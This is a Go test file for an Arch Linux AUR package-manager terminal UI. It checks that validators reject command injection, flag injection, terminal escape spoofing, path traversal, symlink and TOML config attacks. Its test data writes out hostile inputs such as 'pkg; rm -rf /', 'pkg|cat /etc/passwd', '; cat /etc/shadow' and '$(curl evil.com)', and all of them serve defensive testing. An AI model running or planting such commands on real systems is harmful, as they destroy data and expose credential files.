package main

import (
	"os"
	"path/filepath"
	"reflect"
	"slices"
	"strings"
	"testing"

	tea "github.com/charmbracelet/bubbletea"
	"github.com/charmbracelet/lipgloss"
)

// ══════════════════════════════════════════════════════════════════════════════
// Test Infrastructure
// ══════════════════════════════════════════════════════════════════════════════

// mockRunner for capturing interactive command arguments (aliased to MockCommandRunner - TS-04)
type mockRunner = MockCommandRunner

// ══════════════════════════════════════════════════════════════════════════════
// 1. COMMAND INJECTION TESTS
// ══════════════════════════════════════════════════════════════════════════════

func TestCommandInjection(t *testing.T) {
	oldRunner := runner
	t.Cleanup(func() { runner = oldRunner })

	t.Run("PackageName_ShellMetachars_Rejected", func(t *testing.T) {
		// Test various shell injection attempts in package names
		maliciousNames := []string{
			"pkg; rm -rf /",
			"pkg$(whoami)",
			"pkg`id`",
			"pkg|cat /etc/passwd",
			"pkg && malicious",
			"pkg\nmalicious",
			"pkg\rmalicious",
			"pkg > /etc/passwd",
			"pkg < /dev/null",
			"$(curl evil.com)",
			"pkg${IFS}injection",
			"pkg'injection",
			"pkg\"injection",
			"../../etc/passwd",
			"pkg;$(id)",
		}

		for _, name := range maliciousNames {
			if isValidPackageName(name) {
				t.Errorf("isValidPackageName should reject %q but accepted it", name)
			}
		}
	})

	t.Run("PackageName_ValidChars_Accepted", func(t *testing.T) {
		// Ensure legitimate package names still work
		validNames := []string{
			"vim",
			"neovim-git",
			"linux-zen",
			"python-numpy",
			"lib32-mesa",
			"ttf-ms-fonts",
			"package_name",
			"package.name",
			"package+extra",
			"package@version",
			"UPPERCASE",
			"MixedCase123",
		}

		for _, name := range validNames {
			if !isValidPackageName(name) {
				t.Errorf("isValidPackageName should accept %q but rejected it", name)
			}
		}
	})

	t.Run("SanitizePackageNames_FiltersInjection", func(t *testing.T) {
		input := []string{
			"legitimate-pkg",
			"pkg; rm -rf /",
			"another-valid",
			"$(malicious)",
			"safe-package",
		}

		valid, allValid := sanitizePackageNames(input)

		if allValid {
			t.Error("sanitizePackageNames should report not all names are valid")
		}

		if len(valid) != 3 {
			t.Errorf("Expected 3 valid names, got %d: %v", len(valid), valid)
		}

		for _, name := range valid {
			if !isValidPackageName(name) {
				t.Errorf("sanitizePackageNames returned invalid name: %q", name)
			}
		}
	})

	t.Run("BuildAURCommand_NoShellInterpolation", func(t *testing.T) {
		cfg := &Config{
			Commands: CommandConfig{
				AurHelper:    "paru",
				InstallFlags: "--noconfirm --needed",
			},
		}

		// Even with flags, command should be built as array, not shell string
		cmd := BuildAURCommand(cfg, "install", "test-package")

		// Verify no element contains shell metacharacters that would be dangerous
		for _, arg := range cmd {
			if strings.Contains(arg, ";") || strings.Contains(arg, "|") {
				t.Errorf("BuildAURCommand output contains dangerous char: %q", arg)
			}
		}

		// Verify flags are properly tokenized (not as single string)
		foundNoconfirm := false
		foundNeeded := false
		for _, arg := range cmd {
			if arg == "--noconfirm" {
				foundNoconfirm = true
			}
			if arg == "--needed" {
				foundNeeded = true
			}
		}
		if !foundNoconfirm || !foundNeeded {
			t.Errorf("Flags not properly tokenized: %v", cmd)
		}
	})

	t.Run("ExecuteInstallInTerminal_RejectsInjection", func(t *testing.T) {
		mRunner := &mockRunner{}
		runner = mRunner

		m := &model{
			config: Config{
				Commands: CommandConfig{
					AurHelper: "paru",
				},
			},
		}

		// Attempt injection via package name
		packages := []string{"pkg; rm -rf /", "legitimate-pkg"}
		executeInstallInTerminal(m, packages)()
		if got := mRunner.CapturedCalls(); !reflect.DeepEqual(got, [][]string{{"paru", "-S", "--", "legitimate-pkg"}}) {
			t.Errorf("unexpected Install calls: %q", got)
		}
	})

	t.Run("ExecuteRemoveInTerminal_RejectsInjection", func(t *testing.T) {
		mRunner := &mockRunner{}
		runner = mRunner

		m := &model{
			config: Config{
				Commands: CommandConfig{
					AurHelper: "paru",
				},
			},
		}

		packages := []string{"$(whoami)", "valid-pkg", "`id`"}
		executeRemoveInTerminal(m, packages)()
		if got := mRunner.CapturedCalls(); !reflect.DeepEqual(got, [][]string{{"paru", "-Rns", "--", "valid-pkg"}}) {
			t.Errorf("unexpected Remove calls: %q", got)
		}
	})

	t.Run("SearchQuery_Sanitization", func(t *testing.T) {
		cfg := DefaultConfig()
		for _, tc := range []struct{ query, want string }{
			{"pkg; rm -rf /", "pkg-rm--rf-"},
			{"test$(id)", "testid"},
			{"search`whoami`", "searchwhoami"},
			{"query|cat", "querycat"},
		} {
			mock := &MockCommandRunner{}
			searchAURWithContext(t.Context(), &cfg, tc.query, mock)()
			if got := mock.CapturedArgs(); !slices.Equal(got, []string{"paru", "-Ss", "-a", "--", tc.want}) {
				t.Errorf("search %q: got %q", tc.query, got)
			}
		}
	})
}

// ══════════════════════════════════════════════════════════════════════════════
// 2. PRIVILEGE ESCALATION & FLAG INJECTION TESTS
// ══════════════════════════════════════════════════════════════════════════════

func TestPrivilegeEscalation(t *testing.T) {
	oldRunner := runner
	t.Cleanup(func() { runner = oldRunner })

	t.Run("InstallFlags_NoArbitraryExecution", func(t *testing.T) {
		// Attacker tries to inject flags that could lead to code execution
		dangerousFlags := []string{
			"--help; rm -rf /",
			"--config=/etc/passwd",
			"-U /tmp/malicious.pkg.tar.zst", // Local package install
		}

		for _, flags := range dangerousFlags {
			cfg := &Config{
				Commands: CommandConfig{
					AurHelper:    "paru",
					InstallFlags: flags,
				},
			}

			ValidateConfig(cfg)
			cmd := BuildAURCommand(cfg, "install", "test-pkg")
			if cfg.Commands.InstallFlags != "" || !slices.Equal(cmd, []string{"paru", "-S", "--", "test-pkg"}) {
				t.Errorf("flags %q validated to %q, argv %q", flags, cfg.Commands.InstallFlags, cmd)
			}
		}
	})

	t.Run("RemoveFlags_NoEscalation", func(t *testing.T) {
		// Prevent removal of critical system packages via flag injection
		cfg := &Config{
			Commands: CommandConfig{
				AurHelper:   "paru",
				RemoveFlags: "-Rdd --noconfirm", // Dangerous: skips dependency checks
			},
		}

		ValidateConfig(cfg)
		cmd := BuildAURCommand(cfg, "remove", "test-pkg")
		if cfg.Commands.RemoveFlags != "-R --noconfirm" || !slices.Equal(cmd, []string{"paru", "-R", "--noconfirm", "--", "test-pkg"}) {
			t.Errorf("validated flags %q, argv %q", cfg.Commands.RemoveFlags, cmd)
		}
	})

	t.Run("AurHelper_OnlyAllowedValues", func(t *testing.T) {
		tests := []struct {
			input    string
			expected string
		}{
			{"paru", "paru"},
			{"yay", "yay"},
			{"PARU", "paru"},            // Should normalize
			{"YAY", "yay"},              // Should normalize
			{"pacman", "paru"},          // Not allowed, reset to default
			{"rm", "paru"},              // Obvious attack
			{"/bin/bash", "paru"},       // Path injection
			{"paru; rm -rf /", "paru"},  // Command injection attempt
			{"", "paru"},                // Empty
			{"  paru  ", "paru"},        // Whitespace
			{"../../../bin/sh", "paru"}, // Path traversal
		}

		for _, tt := range tests {
			cfg := &Config{
				Commands: CommandConfig{
					AurHelper: tt.input,
				},
			}
			ValidateConfig(cfg)

			if cfg.Commands.AurHelper != tt.expected {
				t.Errorf("AurHelper %q: expected %q, got %q", tt.input, tt.expected, cfg.Commands.AurHelper)
			}
		}
	})

	t.Run("CacheTool_OnlyAllowedValues", func(t *testing.T) {
		tests := []struct {
			input    string
			expected string
		}{
			{"paccache", "paccache"},
			{"rm -rf /", "paccache"},
			{"/bin/bash", "paccache"},
			{"", "paccache"},             // Empty defaults to paccache
			{"  paccache  ", "paccache"}, // Whitespace trimmed
		}

		for _, tt := range tests {
			cfg := &Config{
				Commands: CommandConfig{
					CacheTool: tt.input,
				},
			}
			ValidateConfig(cfg)

			if cfg.Commands.CacheTool != tt.expected {
				t.Errorf("CacheTool %q: expected %q, got %q", tt.input, tt.expected, cfg.Commands.CacheTool)
			}
		}
	})

	t.Run("ExecuteCleanCache_NoArbitraryCommands", func(t *testing.T) {
		mRunner := &mockRunner{}
		runner = mRunner

		m := &model{
			config: Config{
				Commands: CommandConfig{
					CacheTool: "rm -rf /", // Attacker tries to set malicious tool
				},
			},
		}

		// ValidateConfig should have reset this, but let's verify the execution path
		ValidateConfig(&m.config)

		cmd := executeCleanCache(m, confirmCleanKeep3, 3, false)
		if cmd != nil {
			cmd()
		}

		if got := mRunner.CapturedArgs(); !slices.Equal(got, []string{"sudo", "paccache", "-r", "-k", "3"}) {
			t.Errorf("unexpected cache command %q", got)
		}
	})
}

// ══════════════════════════════════════════════════════════════════════════════
// 3. TUI SPOOFING VIA MALICIOUS EXTERNAL DATA TESTS
// ══════════════════════════════════════════════════════════════════════════════

func TestTUISpoofing(t *testing.T) {
	t.Run("PackageDescription_ANSIEscapeStripping", func(t *testing.T) {
		// Malicious package descriptions could contain ANSI escape codes
		// to manipulate the terminal display
		maliciousDescriptions := []string{
			"\x1b[2J\x1b[H",                       // Clear screen, home cursor
			"\x1b]0;HACKED\x07",                   // Set window title
			"\x1b[31mFake Error\x1b[0m",           // Colored text
			"\x1b[?25l",                           // Hide cursor
			"\x1b[1;1H\x1b[2J",                    // Clear and home
			"\x1b[1A\x1b[2K",                      // Move up, clear line
			"\x1b[s\x1b[999;999H\x1b[u",           // Save/restore position
			"Normal text\x1b[999D\x1b[KMalicious", // Overwrite previous content
			"\x1b[?1049h",                         // Switch to alternate screen
			"\x1b[0;0r\x1b[999;999H",              // Set scroll region
		}

		for _, desc := range maliciousDescriptions {
			pkg := Package{
				Name:        "test-pkg",
				Description: sanitizeUntrusted(desc),
			}

			if strings.IndexByte(pkg.Description, 0x1b) >= 0 {
				t.Errorf("sanitizeUntrusted failed to strip ESC from: %q, got: %q", desc, pkg.Description)
			}

			// truncateWithAnsi should handle/preserve ANSI but not allow escape sequences
			// to affect rendering outside the designated area
			truncated := truncateWithAnsi(pkg.Description, 80)

			// The function preserves ANSI for styling, but UI should be constrained
			// Check that output width is bounded and clean of raw non-SGR escapes
			if lipgloss.Width(truncated) > 80 {
				t.Errorf("truncateWithAnsi failed to constrain width for: %q", desc)
			}
			clean := stripSGR(truncated)
			if strings.IndexByte(clean, 0x1b) >= 0 {
				t.Errorf("truncateWithAnsi preserved raw non-SGR ESC for: %q (got %q)", desc, clean)
			}
		}
	})

	t.Run("PackageName_NoControlChars", func(t *testing.T) {
		// Package names with control characters should be rejected
		controlCharNames := []string{
			"pkg\x00null",      // Null byte
			"pkg\x08backspace", // Backspace
			"pkg\x1bESC",       // Escape
			"pkg\x7fDEL",       // Delete
			"pkg\ttab",         // Tab
			"pkg\nnewline",     // Newline
			"pkg\rcarriage",    // Carriage return
		}

		for _, name := range controlCharNames {
			if isValidPackageName(name) {
				t.Errorf("isValidPackageName should reject control chars in %q", name)
			}
		}
	})

	t.Run("PackageName_LeadingDashAndDots", func(t *testing.T) {
		// Names starting with '-' or '.' or standalone symbols must be rejected (S-05)
		hostileNames := []string{
			"-Syu",
			"--remove",
			"-Rns",
			"--noconfirm",
			".",
			"..",
			"-",
			".hidden",
			"-invalid",
		}
		for _, name := range hostileNames {
			if isValidPackageName(name) {
				t.Errorf("isValidPackageName should reject hostile/leading-dash name %q", name)
			}
		}

		// Legitimate packages with embedded dots must remain valid (S-05)
		legitNames := []string{
			"vim",
			"glibc",
			"lib32-foo",
			"@world",
			"db5.3",
			"ffmpeg4.4",
			"litehtml0.9",
			"python-jaraco.classes",
			"vid.stab",
			"aspnet-runtime-9.0",
		}
		for _, name := range legitNames {
			if !isValidPackageName(name) {
				t.Errorf("isValidPackageName should accept legitimate package %q", name)
			}
		}
	})

	t.Run("PackageVersion_TruncationSafe", func(t *testing.T) {
		// Extremely long versions should be safely truncated
		longVersion := strings.Repeat("1.0.", 1000) + "final"

		pkg := Package{
			Name:    "test-pkg",
			Version: longVersion,
		}

		// Truncation should work without panic
		truncated := truncateWithAnsi(pkg.Version, 20)
		if lipgloss.Width(truncated) > 20 {
			t.Errorf("Version truncation failed, width = %d", lipgloss.Width(truncated))
		}
	})

	t.Run("SourceRepository_Validated", func(t *testing.T) {
		useTrueColor(t)
		m := testModel(t, modeInstall, DefaultConfig())
		sources := []string{
			"core",
			"extra",
			"multilib",
			"aur",
			"unknown",
			"<script>alert(1)</script>",
			"\x1b[31mmalicious\x1b[0m",
			"../../../etc",
		}

		for _, source := range sources {
			want := colorWhite
			switch source {
			case "core", "extra", "multilib", "aur":
				want = sourceColors[source]
			}
			summary := m.renderRepoSummary([]Package{{Source: source, Name: "test-pkg"}})
			if summary != "1 "+lipgloss.NewStyle().Foreground(want).Render(source) {
				t.Errorf("incorrect repository summary for %q: %q", source, summary)
			}
		}
	})

	t.Run("FitToBox_BoundsChecking", func(t *testing.T) {
		testCases := []struct {
			input  string
			width  int
			height int
		}{
			{"test", 0, 0},                      // Zero dimensions
			{"test", -1, -1},                    // Negative dimensions
			{"test", 1000000, 1000000},          // Huge dimensions
			{strings.Repeat("x", 10000), 10, 5}, // Large input, small box
			{"", 10, 10},                        // Empty input
			{"line1\nline2\nline3", 5, 1},       // Multi-line, small height
		}

		for _, tc := range testCases {
			// Should not panic
			result := fitToBox(tc.input, tc.width, tc.height)

			// Width should be bounded (if width > 0)
			if tc.width > 0 && lipgloss.Width(result) > tc.width {
				t.Errorf("fitToBox exceeded width: got %d, max %d", lipgloss.Width(result), tc.width)
			}
		}
	})
}

// ══════════════════════════════════════════════════════════════════════════════
// 4. CONFIGURATION AND CACHE HIJACKING TESTS
// ══════════════════════════════════════════════════════════════════════════════

func TestConfigurationHijacking(t *testing.T) {
	t.Run("CacheDir_PathTraversal", func(t *testing.T) {
		tests := []struct {
			input    string
			expected string
		}{
			{"/tmp/gaur/../../../etc/passwd", ""}, // Outside allowed cache roots -> rejected
			{"/var/cache-evil", ""},               // Outside allowed cache roots -> rejected
			{"/etc", ""},                          // Outside allowed cache roots -> rejected
			{"./relative/path", ""},               // Relative should be rejected
			{"../escape/attempt", ""},             // Relative should be rejected
			{"", ""},                              // Empty is OK
			{"/var/cache/pacman/pkg", "/var/cache/pacman/pkg"},
			{"/var/cache/pacman/pkg/./subdir", "/var/cache/pacman/pkg/subdir"}, // Cleaned
		}

		for _, tt := range tests {
			cfg := &Config{
				Advanced: AdvancedConfig{
					CacheDir: tt.input,
				},
			}
			ValidateConfig(cfg)

			if cfg.Advanced.CacheDir != tt.expected {
				t.Errorf("CacheDir %q: expected %q, got %q", tt.input, tt.expected, cfg.Advanced.CacheDir)
			}
		}
	})

	t.Run("ConfigFile_DirectoryPermissions", func(t *testing.T) {
		root := t.TempDir()
		t.Setenv("XDG_CONFIG_HOME", root)
		if _, err := LoadConfig(); err != nil {
			t.Fatal(err)
		}
		info, err := os.Stat(filepath.Join(root, defaultConfigDir))
		if err != nil {
			t.Fatal(err)
		}
		if info.Mode().Perm() != 0700 {
			t.Errorf("config directory mode = %o", info.Mode().Perm())
		}
	})

	t.Run("SymlinkAttack_ConfigFile", func(t *testing.T) {
		for _, save := range []string{"saveConfig", "saveSettingsToDisk"} {
			t.Run(save, func(t *testing.T) {
				path := testConfigPath(t)
				target := filepath.Join(t.TempDir(), "target")
				if err := os.WriteFile(target, []byte("original"), 0600); err != nil {
					t.Fatal(err)
				}
				if err := os.Symlink(target, path); err != nil {
					t.Fatal(err)
				}
				cfg := DefaultConfig()
				cfg.Commands.AurHelper = "yay"
				if save == "saveConfig" {
					if err := saveConfig(path, cfg); err != nil {
						t.Fatal(err)
					}
				} else {
					m := &model{config: cfg, settingsState: settingsState{settingsDirty: true}}
					m.saveSettingsToDisk()
					if m.settingsDirty {
						t.Fatal("settings save failed")
					}
				}
				data, err := os.ReadFile(target)
				if err != nil || string(data) != "original" {
					t.Fatalf("target = %q, err = %v", data, err)
				}
				info, err := os.Lstat(path)
				if err != nil || !info.Mode().IsRegular() {
					t.Fatalf("expected regular replacement, got %v, err = %v", info, err)
				}
				got, err := LoadConfig()
				if err != nil || got.Commands.AurHelper != "yay" {
					t.Fatalf("replacement helper = %q, err = %v", got.Commands.AurHelper, err)
				}
			})
		}
	})

	t.Run("CacheDir_SpecialPaths", func(t *testing.T) {
		t.Setenv("XDG_CACHE_HOME", t.TempDir())
		specialPaths := []string{
			"/dev/null",
			"/proc/self/cwd",
			"/sys/kernel",
			"//double//slashes",
			"/tmp/space in path",
			"/tmp/unicode\u202e",
		}

		for _, path := range specialPaths {
			cfg := &Config{
				Advanced: AdvancedConfig{
					CacheDir: path,
				},
			}
			ValidateConfig(cfg)

			if cfg.Advanced.CacheDir != "" {
				t.Errorf("unexpected allowed path %q for %q", cfg.Advanced.CacheDir, path)
			}
		}
	})

	t.Run("TOMLInjection", func(t *testing.T) {
		t.Setenv("XDG_CACHE_HOME", t.TempDir())
		// Write malicious TOML content
		maliciousTOML := `
[commands]
aur_helper = "paru\"; rm -rf /"
install_flags = "--noconfirm\" && curl evil.com"

[advanced]
debounce_ms = 321
cache_dir = "/tmp/$(whoami)"
`
		if err := os.WriteFile(testConfigPath(t), []byte(maliciousTOML), 0600); err != nil {
			t.Fatal(err)
		}
		cfg, err := LoadConfig()
		if err != nil {
			t.Fatal(err)
		}
		if cfg.Commands.AurHelper != "paru" || cfg.Commands.InstallFlags != "" || cfg.Advanced.CacheDir != "" || cfg.Advanced.DebounceMs != 321 {
			t.Errorf("unexpected loaded config: %+v %+v", cfg.Commands, cfg.Advanced)
		}
	})
}

// ══════════════════════════════════════════════════════════════════════════════
// 5. ADDITIONAL SECURITY EDGE CASES
// ══════════════════════════════════════════════════════════════════════════════

func TestSecurityEdgeCases(t *testing.T) {
	t.Run("EmptyPackageList_NoExecution", func(t *testing.T) {
		mRunner := &mockRunner{}
		setTestRunner(t, mRunner)

		m := &model{
			config: Config{
				Commands: CommandConfig{
					AurHelper: "paru",
				},
			},
		}

		// Empty package list should not execute
		cmd := executeInstallInTerminal(m, []string{})
		msg := cmd()
		ec, ok := msg.(execCompleteMsg)
		if !ok || ec.operation != confirmInstall || ec.err == nil || ec.err.Error() != "no valid package names" {
			t.Errorf("unexpected completion: %#v", msg)
		}
		if calls := mRunner.CapturedCalls(); len(calls) != 0 {
			t.Errorf("unexpected execution: %q", calls)
		}
	})

	t.Run("AllInvalidPackages_NoExecution", func(t *testing.T) {
		mRunner := &mockRunner{}
		setTestRunner(t, mRunner)

		m := &model{
			config: Config{
				Commands: CommandConfig{
					AurHelper: "paru",
				},
			},
		}

		// All malicious names should result in no execution
		packages := []string{"$(rm -rf /)", "; cat /etc/shadow", "`whoami`"}
		cmd := executeInstallInTerminal(m, packages)
		msg := cmd()
		ec, ok := msg.(execCompleteMsg)
		if !ok || ec.operation != confirmInstall || ec.err == nil || ec.err.Error() != "no valid package names" {
			t.Errorf("unexpected completion: %#v", msg)
		}
		if calls := mRunner.CapturedCalls(); len(calls) != 0 {
			t.Errorf("unexpected execution: %q", calls)
		}
	})

	t.Run("UnicodeNormalization_PackageNames", func(t *testing.T) {
		// Unicode lookalike attacks
		lookalikes := []string{
			"pаru",       // Cyrillic 'а' instead of Latin 'a'
			"ｐaru",       // Fullwidth 'p'
			"par\u200Bu", // Zero-width space
			"par\u00ADu", // Soft hyphen
		}

		for _, name := range lookalikes {
			if isValidPackageName(name) {
				t.Errorf("Unicode lookalike should be rejected: %q (bytes: %x)", name, []byte(name))
			}
		}
	})

	t.Run("ExtremelyLongInput", func(t *testing.T) {
		// Test for buffer issues with extremely long input
		longName := strings.Repeat("a", 100000)

		names, ok := sanitizePackageNames([]string{longName})
		if !isValidPackageName(longName) || !ok || !slices.Equal(names, []string{longName}) {
			t.Error("valid long name was rejected or changed")
		}
		// Test null bytes in package names
		nullByteInputs := []string{
			"pkg\x00name",
			"\x00package",
			"package\x00",
		}

		for _, input := range nullByteInputs {
			if isValidPackageName(input) {
				t.Errorf("Null byte in package name should be rejected: %q", input)
			}
		}
	})

	t.Run("OverlayOnBase_Bounds", func(t *testing.T) {
		// Test overlay compositing with edge cases
		testCases := []struct {
			base       string
			overlay    string
			baseWidth  int
			baseHeight int
		}{
			{"base", "overlay", 0, 0},
			{"base", "", 10, 10},
			{"", "overlay", 10, 10},
			{"base\nbase", "over", 10, 1},
			{strings.Repeat("x", 1000), strings.Repeat("y", 2000), 50, 10},
		}

		for i, tc := range testCases {
			// Should not panic
			func() {
				defer func() {
					if r := recover(); r != nil {
						t.Errorf("Case %d panicked: %v", i, r)
					}
				}()
				_ = overlayOnBase(tc.base, tc.overlay, tc.baseWidth, tc.baseHeight)
			}()
		}
	})
}

// ══════════════════════════════════════════════════════════════════════════════
// LEGACY TESTS (kept for backward compatibility)
// ══════════════════════════════════════════════════════════════════════════════

func TestSecurityFixes(t *testing.T) {

	t.Run("ValidateConfig_CacheDir_Normalization", func(t *testing.T) {
		cfg := &Config{
			Advanced: AdvancedConfig{
				CacheDir: "/var/cache/pacman/pkg/../pkg",
			},
		}
		ValidateConfig(cfg)
		expected := filepath.Clean("/var/cache/pacman/pkg/../pkg")
		if cfg.Advanced.CacheDir != expected {
			t.Errorf("Expected CacheDir to be normalized to %q, got %q", expected, cfg.Advanced.CacheDir)
		}
	})

	t.Run("ExecuteCleanCache_NoInterpolation", func(t *testing.T) {
		root := t.TempDir()
		t.Setenv("XDG_CACHE_HOME", root)
		pkg := filepath.Join(root, "pkg; echo example")
		if err := os.Mkdir(pkg, 0700); err != nil {
			t.Fatal(err)
		}
		mock := &MockCommandRunner{InteractiveFunc: func(exit func(error) tea.Msg, _ string, _ ...string) tea.Cmd {
			return func() tea.Msg { return exit(nil) }
		}}
		m := &model{config: DefaultConfig(), runner: mock}
		m.config.Advanced.CacheDir = root
		msg := executeCleanCache(m, confirmCleanKeep3, 3, false)()
		if ec, ok := msg.(execCompleteMsg); !ok || ec.err != nil || ec.operation != confirmCleanKeep3 {
			t.Fatalf("unexpected completion: %#v", msg)
		}
		want := [][]string{{"sudo", "paccache", "-r", "-k", "3"}, {"paccache", "-q", "-r", "-c", pkg, "-k", "3"}}
		if got := mock.CapturedCalls(); !reflect.DeepEqual(got, want) {
			t.Errorf("got %q, want %q", got, want)
		}
	})
}
